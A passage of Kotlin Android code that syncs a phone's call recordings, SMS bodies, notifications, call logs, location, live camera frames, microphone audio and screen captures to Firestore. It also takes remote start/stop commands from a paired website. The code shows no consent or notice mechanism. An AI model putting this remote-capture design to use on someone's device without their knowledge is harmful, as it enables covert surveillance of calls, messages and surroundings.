        if (targetSessions.isEmpty()) return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = getDeviceDisplayName()
        val safeCallType = when (recording.callType.uppercase(Locale.US)) {
            "INCOMING", "OUTGOING", "MANUAL", "UNKNOWN" -> recording.callType.uppercase(Locale.US)
            else -> "UNKNOWN"
        }
        val safeNumber = recording.phoneNumber.ifBlank { "Unknown" }.take(100)
        val safeAudio = recording.audioBase64.takeIf { it.isNotEmpty() && it.length <= 750_000 } ?: return@withContext false
        val safeMime = recording.mimeType.ifBlank { "audio/mp4" }.take(50)
        val safeTs = recording.timestampMs.coerceIn(1L, System.currentTimeMillis())

        val payload = hashMapOf<String, Any>(
            "id" to recording.id.take(128),
            "phoneNumber" to safeNumber,
            "callType" to safeCallType,
            "durationSec" to recording.durationSec.coerceIn(0L, 86400L),
            "audioBase64" to safeAudio,
            "mimeType" to safeMime,
            "deviceName" to deviceName,
            "createdAt" to Timestamp(Date(safeTs))
        )
        recording.contactName?.takeIf { it.isNotBlank() }?.let {
            payload["contactName"] = it.take(120)
        }
        val lat = recording.latitude
        val lng = recording.longitude
        if (lat != null && lng != null && lat in -90.0..90.0 && lng in -180.0..180.0) {
            payload["latitude"] = lat
            payload["longitude"] = lng
        }
        recording.locationLabel?.takeIf { it.isNotBlank() }?.let {
            payload["locationLabel"] = it.take(200)
        }

        val fs = if (ensureFirebaseAvailable(appContext)) getNamedFirestore(appContext, dbId) else null
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        var anyOk = false
        for (sessionId in targetSessions) {
            var ok = false
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("call_recordings")
                        .document(recording.id.take(128))
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore call_recording write error ($sessionId): ${e.message}")
                }
            }

            if (!ok) {
                ok = writeCallRecordingViaRest(
                    projectId = projectId,
                    databaseId = dbId,
                    sessionId = sessionId,
                    recording = recording.copy(
                        phoneNumber = safeNumber,
                        callType = safeCallType,
                        audioBase64 = safeAudio,
                        mimeType = safeMime,
                        timestampMs = safeTs
                    ),
                    deviceName = deviceName
                )
            }
            if (ok) {
                anyOk = true
                try {
                    enforceCallRecordingCap(appContext, sessionId, MAX_CLOUD_CALL_RECORDINGS)
                } catch (e: Throwable) {
                    Log.w(TAG, "Call recording 50-item auto-prune skipped ($sessionId): ${e.message}")
                }
            }
        }
        anyOk
    }

    const val MAX_CLOUD_CALL_RECORDINGS = 50

    /**
     * Automatically deletes the oldest call recordings in `/pairing_sessions/{sessionId}/call_recordings`
     * whenever total count exceeds [maxRecords] (default 50).
     */
    suspend fun enforceCallRecordingCap(
        context: Context,
        sessionId: String,
        maxRecords: Int = MAX_CLOUD_CALL_RECORDINGS
    ): Int = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        if (sessionId.isBlank() || maxRecords <= 0) return@withContext 0
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
        val fs = if (ensureFirebaseAvailable(appContext)) getNamedFirestore(appContext, dbId) else null

        if (fs != null) {
            try {
                val snap = fs.collection("pairing_sessions")
                    .document(sessionId)
                    .collection("call_recordings")
                    .orderBy("createdAt", Query.Direction.DESCENDING)
                    .get()
                    .await()
                val docs = snap.documents
                if (docs.size <= maxRecords) return@withContext 0

                val excess = docs.drop(maxRecords)
                var deleted = 0
                for (doc in excess) {
                    try {
                        doc.reference.delete().await()
                        deleted++
                    } catch (e: Exception) {
                        Log.w(TAG, "Failed deleting excess recording ${doc.id}: ${e.message}")
                    }
                }
                if (deleted > 0) {
                    Log.i(TAG, "Auto-deleted $deleted oldest call recording(s) beyond $maxRecords for session $sessionId")
                }
                return@withContext deleted
            } catch (e: Exception) {
                Log.w(TAG, "SDK enforceCallRecordingCap fallback to REST ($sessionId): ${e.message}")
            }
        }

        enforceCallRecordingCapViaRest(
            projectId = projectId,
            databaseId = dbId,
            sessionId = sessionId,
            maxRecords = maxRecords
        )
    }

    private suspend fun enforceCallRecordingCapViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        maxRecords: Int
    ): Int = withContext(Dispatchers.IO) {
        try {
            val runQueryUrl =
                "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId:runQuery"
            val queryJson = JSONObject().apply {
                put("structuredQuery", JSONObject().apply {
                    put("from", JSONArray().put(JSONObject().put("collectionId", "call_recordings")))
                    put(
                        "orderBy",
                        JSONArray().put(
                            JSONObject()
                                .put("field", JSONObject().put("fieldPath", "createdAt"))
                                .put("direction", "DESCENDING")
                        )
                    )
                    put(
                        "select",
                        JSONObject().put(
                            "fields",
                            JSONArray().put(JSONObject().put("fieldPath", "id"))
                        )
                    )
                    put("limit", 150)
                })
            }.toString()

            val queryReq = Request.Builder()
                .url(runQueryUrl)
                .post(queryJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            val docNames = mutableListOf<String>()
            httpClient.newCall(queryReq).execute().use { resp ->
                if (!resp.isSuccessful) return@withContext 0
                val body = resp.body?.string().orEmpty()
                if (body.isBlank()) return@withContext 0
                val arr = JSONArray(body)
                for (i in 0 until arr.length()) {
                    val item = arr.optJSONObject(i) ?: continue
                    val docObj = item.optJSONObject("document") ?: continue
                    val name = docObj.optString("name", "")
                    if (name.isNotBlank()) docNames.add(name)
                }
            }

            if (docNames.size <= maxRecords) return@withContext 0
            val excess = docNames.drop(maxRecords)
            var deleted = 0
            for (fullDocName in excess) {
                try {
                    val delUrl = "https://firestore.googleapis.com/v1/$fullDocName"
                    val delReq = Request.Builder().url(delUrl).delete().build()
                    httpClient.newCall(delReq).execute().use { delResp ->
                        if (delResp.isSuccessful) deleted++
                    }
                } catch (_: Throwable) {
                }
            }
            deleted
        } catch (t: Throwable) {
            Log.w(TAG, "REST enforceCallRecordingCap error: ${t.message}")
            0
        }
    }

    /**
     * Listens for remote call recorder commands (START, STOP) issued by the paired Website
     * on `/pairing_sessions/{sessionId}/call_recorder/live`.
     */
    fun listenToRemoteCallRecorderCommands(
        context: Context,
        sessionId: String,
        onCommand: (RemoteCallRecorderCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("call_recorder")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Call recorder Firestore listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startCallRecorderRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val targetNumber = snapshot.getString("targetNumber")?.trim() ?: ""
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(RemoteCallRecorderCommand(cmd, cmdSeq, targetNumber, status, updatedAtMs))
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach call recorder listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }

        return startCallRecorderRestPolling(projectId, dbId, sessionId, onCommand)
    }

    /**
     * Publishes call recorder status and elapsed duration to `/pairing_sessions/{sessionId}/call_recorder/live`.
     */
    suspend fun publishRemoteCallRecorderState(
        context: Context,
        sessionId: String? = null,
        status: String? = null,
        targetNumber: String? = null,
        durationSec: Long? = null,
        errorMessage: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targets = if (!sessionId.isNullOrBlank()) {
            listOf(sessionId)
        } else {
            getAllTargetSessionIds(appContext)
        }
        if (targets.isEmpty()) return@withContext false

        val dbId = resolveDatabaseId(appContext)
        val deviceName = "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".take(100)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        var anyOk = false
        for (targetSession in targets) {
            val payload = hashMapOf<String, Any>(
                "id" to "live",
                "deviceName" to deviceName,
                "updatedAt" to FieldValue.serverTimestamp()
            )
            status?.let { payload["status"] = it }
            targetNumber?.let { payload["targetNumber"] = it.take(100) }
            durationSec?.let { payload["durationSec"] = it.coerceIn(0L, 86400L) }
            errorMessage?.let { payload["errorMessage"] = it.take(300) }

            var ok = false
            if (ensureFirebaseAvailable(appContext)) {
                val fs = getNamedFirestore(appContext, dbId)
                if (fs != null) {
                    try {
                        fs.collection("pairing_sessions")
                            .document(targetSession)
                            .collection("call_recorder")
                            .document("live")
                            .set(payload, SetOptions.merge())
                            .await()
                        ok = true
                    } catch (e: Exception) {
                        Log.w(TAG, "Firestore call_recorder state write error ($targetSession): ${e.message}")
                    }
                }
            }

            if (!ok) {
                ok = writeCallRecorderStateViaRest(
                    projectId = projectId,
                    databaseId = dbId,
                    sessionId = targetSession,
                    deviceName = deviceName,
                    status = status,
                    targetNumber = targetNumber?.take(100),
                    durationSec = durationSec,
                    errorMessage = errorMessage
                )
            }
            if (ok) anyOk = true
        }
        anyOk
    }

    private fun getNamedFirestore(context: Context, databaseId: String): FirebaseFirestore? {
        return try {
            FirebaseFirestore.getInstance(databaseId)
        } catch (t: Throwable) {
            Log.w(TAG, "Named Firestore unavailable ($databaseId): ${t.message}")
            null
        }
    }

    private fun ensureFirebaseAvailable(context: Context): Boolean {
        return try {
            val appContext = context.applicationContext ?: context
            if (FirebaseApp.getApps(appContext).isNotEmpty()) {
                true
            } else {
                FirebaseApp.initializeApp(appContext) != null
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firebase unavailable during pairing: ${t.message}")
            false
        }
    }

    @Suppress("DiscouragedApi")
    private fun resolveStringResource(context: Context, name: String): String? {
        return try {
            val id = context.resources.getIdentifier(name, "string", context.packageName)
            if (id != 0) context.getString(id).takeIf { it.isNotBlank() } else null
        } catch (_: Throwable) {
            null
        }
    }

    private suspend fun writePairingSessionViaRest(
        projectId: String,
        databaseId: String,
        docId: String,
        sessionId: String,
        deviceId: String,
        deviceName: String,
        userId: String,
        userEmail: String,
        connectedAtMs: Long,
        pairingNonce: String
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date(connectedAtMs))

            val fields = JSONObject().apply {
                put("sessionId", JSONObject().put("stringValue", sessionId))
                put("deviceId", JSONObject().put("stringValue", deviceId))
                put("status", JSONObject().put("stringValue", "CONNECTED"))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("userId", JSONObject().put("stringValue", userId))
                put("userEmail", JSONObject().put("stringValue", userEmail))
                put("connectedAtMs", JSONObject().put("integerValue", connectedAtMs.toString()))
                put("pairingNonce", JSONObject().put("stringValue", pairingNonce))
                put("connectedAt", JSONObject().put("timestampValue", nowIso))
                put("createdAt", JSONObject().put("timestampValue", nowIso))
            }
            val bodyJson = JSONObject().put("fields", fields).toString()

            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$docId" +
                "?updateMask.fieldPaths=sessionId&updateMask.fieldPaths=deviceId&updateMask.fieldPaths=status&updateMask.fieldPaths=deviceName&updateMask.fieldPaths=userId&updateMask.fieldPaths=userEmail&updateMask.fieldPaths=connectedAtMs&updateMask.fieldPaths=pairingNonce&updateMask.fieldPaths=connectedAt&updateMask.fieldPaths=createdAt"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                if (response.isSuccessful) {
                    true
                } else {
                    Log.w(TAG, "Firestore REST pairing failed (${response.code})")
                    false
                }
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST pairing exception: ${t.message}")
            false
        }
    }

    private suspend fun writeMessageViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        docId: String,
        message: MessageEntity
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val safeTs = message.timestamp.coerceIn(1L, System.currentTimeMillis())
            val msgIso = isoFormat.format(Date(safeTs))
            val safeCategory = message.category.uppercase(Locale.US).let {
                if (it in ALLOWED_CATEGORIES) it else "PERSONAL"
            }

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", docId))
                put("threadAddress", JSONObject().put("stringValue", message.threadAddress.ifBlank { "Unknown" }.take(100)))
                put("senderAddress", JSONObject().put("stringValue", message.senderAddress.ifBlank { "Unknown" }.take(100)))
                put("recipientAddress", JSONObject().put("stringValue", message.recipientAddress.ifBlank { "Self" }.take(100)))
                put("body", JSONObject().put("stringValue", message.body.take(5000)))
                put("isIncoming", JSONObject().put("booleanValue", message.isIncoming))
                put("category", JSONObject().put("stringValue", safeCategory))
                put("createdAt", JSONObject().put("timestampValue", msgIso))
            }
            val bodyJson = JSONObject().put("fields", fields).toString()

            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/messages/$docId" +
                "?updateMask.fieldPaths=id&updateMask.fieldPaths=threadAddress&updateMask.fieldPaths=senderAddress&updateMask.fieldPaths=recipientAddress&updateMask.fieldPaths=body&updateMask.fieldPaths=isIncoming&updateMask.fieldPaths=category&updateMask.fieldPaths=createdAt"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST message sync exception: ${t.message}")
            false
        }
    }

    private suspend fun writeNotificationViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        docId: String,
        title: String,
        body: String,
        appName: String,
        packageName: String,
        sourceDevice: String,
        category: String,
        isTest: Boolean,
        timestampMs: Long
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val msgIso = isoFormat.format(Date(timestampMs))

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", docId))
                put("title", JSONObject().put("stringValue", title))
                put("body", JSONObject().put("stringValue", body))
                put("appName", JSONObject().put("stringValue", appName))
                put("packageName", JSONObject().put("stringValue", packageName))
                put("sourceDevice", JSONObject().put("stringValue", sourceDevice))
                put("category", JSONObject().put("stringValue", category))
                put("isTest", JSONObject().put("booleanValue", isTest))
                put("createdAt", JSONObject().put("timestampValue", msgIso))
            }
            val bodyJson = JSONObject().put("fields", fields).toString()

            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/notifications/$docId" +
                "?updateMask.fieldPaths=id&updateMask.fieldPaths=title&updateMask.fieldPaths=body&updateMask.fieldPaths=appName&updateMask.fieldPaths=packageName&updateMask.fieldPaths=sourceDevice&updateMask.fieldPaths=category&updateMask.fieldPaths=isTest&updateMask.fieldPaths=createdAt"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST notification sync exception: ${t.message}")
            false
        }
    }

    private suspend fun writeCameraStateViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        status: String?,
        lens: String?,
        torchOn: Boolean?,
        frameBase64: String?,
        hdFrameBase64: String?,
        frameSeq: Int?,
        hdSeq: Int?,
        width: Int?,
        height: Int?,
        errorMessage: String?
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", nowIso))
                status?.let { put("status", JSONObject().put("stringValue", it)) }
                lens?.let { put("lens", JSONObject().put("stringValue", it)) }
                torchOn?.let { put("torchOn", JSONObject().put("booleanValue", it)) }
                frameBase64?.let { put("frameBase64", JSONObject().put("stringValue", it)) }
                hdFrameBase64?.let { put("hdFrameBase64", JSONObject().put("stringValue", it)) }
                frameSeq?.let { put("frameSeq", JSONObject().put("integerValue", it.toString())) }
                hdSeq?.let { put("hdSeq", JSONObject().put("integerValue", it.toString())) }
                width?.let { put("width", JSONObject().put("integerValue", it.toString())) }
                height?.let { put("height", JSONObject().put("integerValue", it.toString())) }
                errorMessage?.let { put("errorMessage", JSONObject().put("stringValue", it.take(300))) }
            }

            val maskFields = mutableListOf("id", "deviceName", "updatedAt")
            if (status != null) maskFields.add("status")
            if (lens != null) maskFields.add("lens")
            if (torchOn != null) maskFields.add("torchOn")
            if (frameBase64 != null) maskFields.add("frameBase64")
            if (hdFrameBase64 != null) maskFields.add("hdFrameBase64")
            if (frameSeq != null) maskFields.add("frameSeq")
            if (hdSeq != null) maskFields.add("hdSeq")
            if (width != null) maskFields.add("width")
            if (height != null) maskFields.add("height")
            if (errorMessage != null) maskFields.add("errorMessage")

            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/camera/live?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST camera sync exception: ${t.message}")
            false
        }
    }

    private suspend fun writeMicStateViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        status: String?,
        audioBase64: String?,
        chunkSeq: Int?,
        sampleRate: Int?,
        audioLevel: Int?,
        errorMessage: String?
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", nowIso))
                status?.let { put("status", JSONObject().put("stringValue", it)) }
                audioBase64?.let { put("audioBase64", JSONObject().put("stringValue", it)) }
                chunkSeq?.let { put("chunkSeq", JSONObject().put("integerValue", it.coerceAtLeast(0).toString())) }
                sampleRate?.let { put("sampleRate", JSONObject().put("integerValue", it.coerceIn(8000, 48000).toString())) }
                audioLevel?.let { put("audioLevel", JSONObject().put("integerValue", it.coerceIn(0, 100).toString())) }
                errorMessage?.let { put("errorMessage", JSONObject().put("stringValue", it.take(300))) }
            }

            val maskFields = mutableListOf("id", "deviceName", "updatedAt")
            if (status != null) maskFields.add("status")
            if (audioBase64 != null) maskFields.add("audioBase64")
            if (chunkSeq != null) maskFields.add("chunkSeq")
            if (sampleRate != null) maskFields.add("sampleRate")
            if (audioLevel != null) maskFields.add("audioLevel")
            if (errorMessage != null) maskFields.add("errorMessage")

            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/microphone/live?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST mic sync exception: ${t.message}")
            false
        }
    }

    private suspend fun writeCallLogViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        call: DeviceCallLogItem
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val safeTs = call.timestampMs.coerceIn(1L, System.currentTimeMillis())
            val callIso = isoFormat.format(Date(safeTs))

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", call.id))
                put("number", JSONObject().put("stringValue", call.number.ifBlank { "Unknown" }.take(100)))
                put("callType", JSONObject().put("stringValue", call.callType))
                put("durationSec", JSONObject().put("integerValue", call.durationSec.coerceIn(0L, 864000L).toString()))
                put("createdAt", JSONObject().put("timestampValue", callIso))
                call.contactName?.takeIf { it.isNotBlank() }?.let {
                    put("contactName", JSONObject().put("stringValue", it.take(120)))
                }
                call.simLabel?.takeIf { it.isNotBlank() }?.let {
                    put("simLabel", JSONObject().put("stringValue", it.take(40)))
                }
            }

            val maskFields = mutableListOf("id", "number", "callType", "durationSec", "createdAt")
            if (!call.contactName.isNullOrBlank()) maskFields.add("contactName")
            if (!call.simLabel.isNullOrBlank()) maskFields.add("simLabel")
            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/call_logs/${call.id}?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST call_log sync exception: ${t.message}")
            false
        }
    }

    private fun startCameraRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (RemoteCameraCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val fields = fetchFirestoreDocFieldsViaRest(
                        "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/camera/live"
                    )
                    if (fields != null) {
                        val cmd = fields.optJSONObject("command")?.optString("stringValue")?.trim().orEmpty().ifBlank { "NONE" }
                        val cmdSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                        val status = fields.optJSONObject("status")?.optString("stringValue")?.trim().orEmpty().ifBlank { "IDLE" }
                        val updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) {
                                onCommand(RemoteCameraCommand(cmd, cmdSeq, status, updatedAtMs))
                            }
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Camera REST poll tick error: ${t.message}")
                }
                delay(1200)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private suspend fun writeScreenMonitorStateViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        status: String?,
        permissionGranted: Boolean?,
        quality: String?,
        frameBase64: String?,
        hdFrameBase64: String?,
        frameSeq: Int?,
        hdSeq: Int?,
        width: Int?,
        height: Int?,
        errorMessage: String?
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", nowIso))
                status?.let { put("status", JSONObject().put("stringValue", it)) }
                permissionGranted?.let { put("permissionGranted", JSONObject().put("booleanValue", it)) }
                quality?.let { put("quality", JSONObject().put("stringValue", if (it == "HD") "HD" else "SD")) }
                frameBase64?.let { put("frameBase64", JSONObject().put("stringValue", it)) }
                hdFrameBase64?.let { put("hdFrameBase64", JSONObject().put("stringValue", it)) }
                frameSeq?.let { put("frameSeq", JSONObject().put("integerValue", it.toString())) }
                hdSeq?.let { put("hdSeq", JSONObject().put("integerValue", it.toString())) }
                width?.let { put("width", JSONObject().put("integerValue", it.toString())) }
                height?.let { put("height", JSONObject().put("integerValue", it.toString())) }
                errorMessage?.let { put("errorMessage", JSONObject().put("stringValue", it.take(300))) }
            }

            val maskFields = mutableListOf("id", "deviceName", "updatedAt")
            if (status != null) maskFields.add("status")
            if (permissionGranted != null) maskFields.add("permissionGranted")
            if (quality != null) maskFields.add("quality")
            if (frameBase64 != null) maskFields.add("frameBase64")
            if (hdFrameBase64 != null) maskFields.add("hdFrameBase64")
            if (frameSeq != null) maskFields.add("frameSeq")
            if (hdSeq != null) maskFields.add("hdSeq")
            if (width != null) maskFields.add("width")
            if (height != null) maskFields.add("height")
            if (errorMessage != null) maskFields.add("errorMessage")

            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/screen_monitor/live?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST screen monitor sync exception: ${t.message}")
            false
        }
    }

    private fun startScreenMonitorRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (ScreenMonitorCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val fields = fetchFirestoreDocFieldsViaRest(
                        "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/screen_monitor/live"
                    )
                    if (fields != null) {
                        val cmd = fields.optJSONObject("command")?.optString("stringValue")?.trim().orEmpty().ifBlank { "NONE" }
                        val cmdSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                        val status = fields.optJSONObject("status")?.optString("stringValue")?.trim().orEmpty().ifBlank { "IDLE" }
                        val quality = fields.optJSONObject("quality")?.optString("stringValue")?.trim()?.takeIf { it == "HD" || it == "SD" } ?: "SD"
                        val updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) {
                                onCommand(ScreenMonitorCommand(cmd, cmdSeq, status, quality, updatedAtMs))
                            }
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Screen monitor REST poll tick error: ${t.message}")
                }
                delay(1200)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun writeScreenControlStateViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        controlEnabled: Boolean?,
        status: String?,
        screenWidth: Int?,
        screenHeight: Int?,
        lastExecutedSeq: Long?,
        lastActionResult: String?
    ): Boolean {
        return try {
            val nowIso = java.time.Instant.now().toString()
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("deviceName", JSONObject().put("stringValue", deviceName.take(100)))
                put("updatedAt", JSONObject().put("timestampValue", nowIso))
                controlEnabled?.let { put("controlEnabled", JSONObject().put("booleanValue", it)) }
                status?.let { put("status", JSONObject().put("stringValue", it)) }
                screenWidth?.let { put("screenWidth", JSONObject().put("integerValue", it.coerceIn(0, 8192).toString())) }
                screenHeight?.let { put("screenHeight", JSONObject().put("integerValue", it.coerceIn(0, 8192).toString())) }
                lastExecutedSeq?.let { put("lastExecutedSeq", JSONObject().put("integerValue", it.coerceAtLeast(0L).toString())) }
                lastActionResult?.let { put("lastActionResult", JSONObject().put("stringValue", it.take(300))) }
            }

            val maskFields = mutableListOf("id", "deviceName", "updatedAt")
            if (controlEnabled != null) maskFields.add("controlEnabled")
            if (status != null) maskFields.add("status")
            if (screenWidth != null) maskFields.add("screenWidth")
            if (screenHeight != null) maskFields.add("screenHeight")
            if (lastExecutedSeq != null) maskFields.add("lastExecutedSeq")
            if (lastActionResult != null) maskFields.add("lastActionResult")

            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
